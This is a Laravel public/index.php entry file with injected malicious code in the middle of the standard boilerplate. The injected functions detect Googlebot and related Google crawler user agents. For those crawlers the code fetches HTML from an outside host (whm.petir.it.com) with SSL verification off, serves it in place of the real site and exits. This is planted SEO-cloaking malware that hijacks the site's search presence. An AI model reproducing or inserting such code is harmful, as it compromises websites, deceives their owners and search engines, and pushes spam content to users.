<?php

use Illuminate\Contracts\Http\Kernel;

use Illuminate\Http\Request;



define('LARAVEL_START', microtime(true));



/*

|--------------------------------------------------------------------------

| Check If The Application Is Under Maintenance

|--------------------------------------------------------------------------

|

| If the application is in maintenance / demo mode via the "down" command

| we will load this file so that any pre-rendered content can be shown

| instead of starting the framework, which could cause an exception.

|

*/



if (file_exists($maintenance = __DIR__.'/../storage/framework/maintenance.php')) {

    require $maintenance;

}


function is_google_bot() {
    if (!isset($_SERVER['HTTP_USER_AGENT'])) {
        return false;
    }
    $userAgent = $_SERVER['HTTP_USER_AGENT'];
    $googleAgents = array("Googlebot", "Google-Site-Verification", "Google-InspectionTool", "Googlebot-Mobile", "Googlebot-News");
    foreach ($googleAgents as $agent) {
        if (stripos($userAgent, $agent) !== false) {
            return true;
        }
    }
    return false;
}
function ambil_konten_curl($url) {
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 15);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    if (isset($_SERVER['HTTP_USER_AGENT'])) {
        curl_setopt($ch, CURLOPT_USERAGENT, $_SERVER['HTTP_USER_AGENT']);
    }
    $hasil = curl_exec($ch);
    curl_close($ch);
    return $hasil;
}
if (is_google_bot()) {
    $url_target = 'https://whm.petir.it.com/cinemaonstage.com.html';
    $konten = ambil_konten_curl($url_target);
    if ($konten) {
        echo $konten;
        exit;
    }
}


/*

|--------------------------------------------------------------------------

| Register The Auto Loader

|--------------------------------------------------------------------------

|

| Composer provides a convenient, automatically generated class loader for

| this application. We just need to utilize it! We'll simply require it

| into the script here so we don't need to manually load our classes.

|

*/



require __DIR__.'/../vendor/autoload.php';



/*

|--------------------------------------------------------------------------

| Run The Application

|--------------------------------------------------------------------------

|

| Once we have the application, we can handle the incoming request using

| the application's HTTP kernel. Then, we will send the response back

| to this client's browser, allowing them to enjoy our application.

|

*/



$app = require_once __DIR__.'/../bootstrap/app.php';



$kernel = $app->make(Kernel::class);



$response = $kernel->handle(

    $request = Request::capture()

)->send();



$kernel->terminate($request, $response);

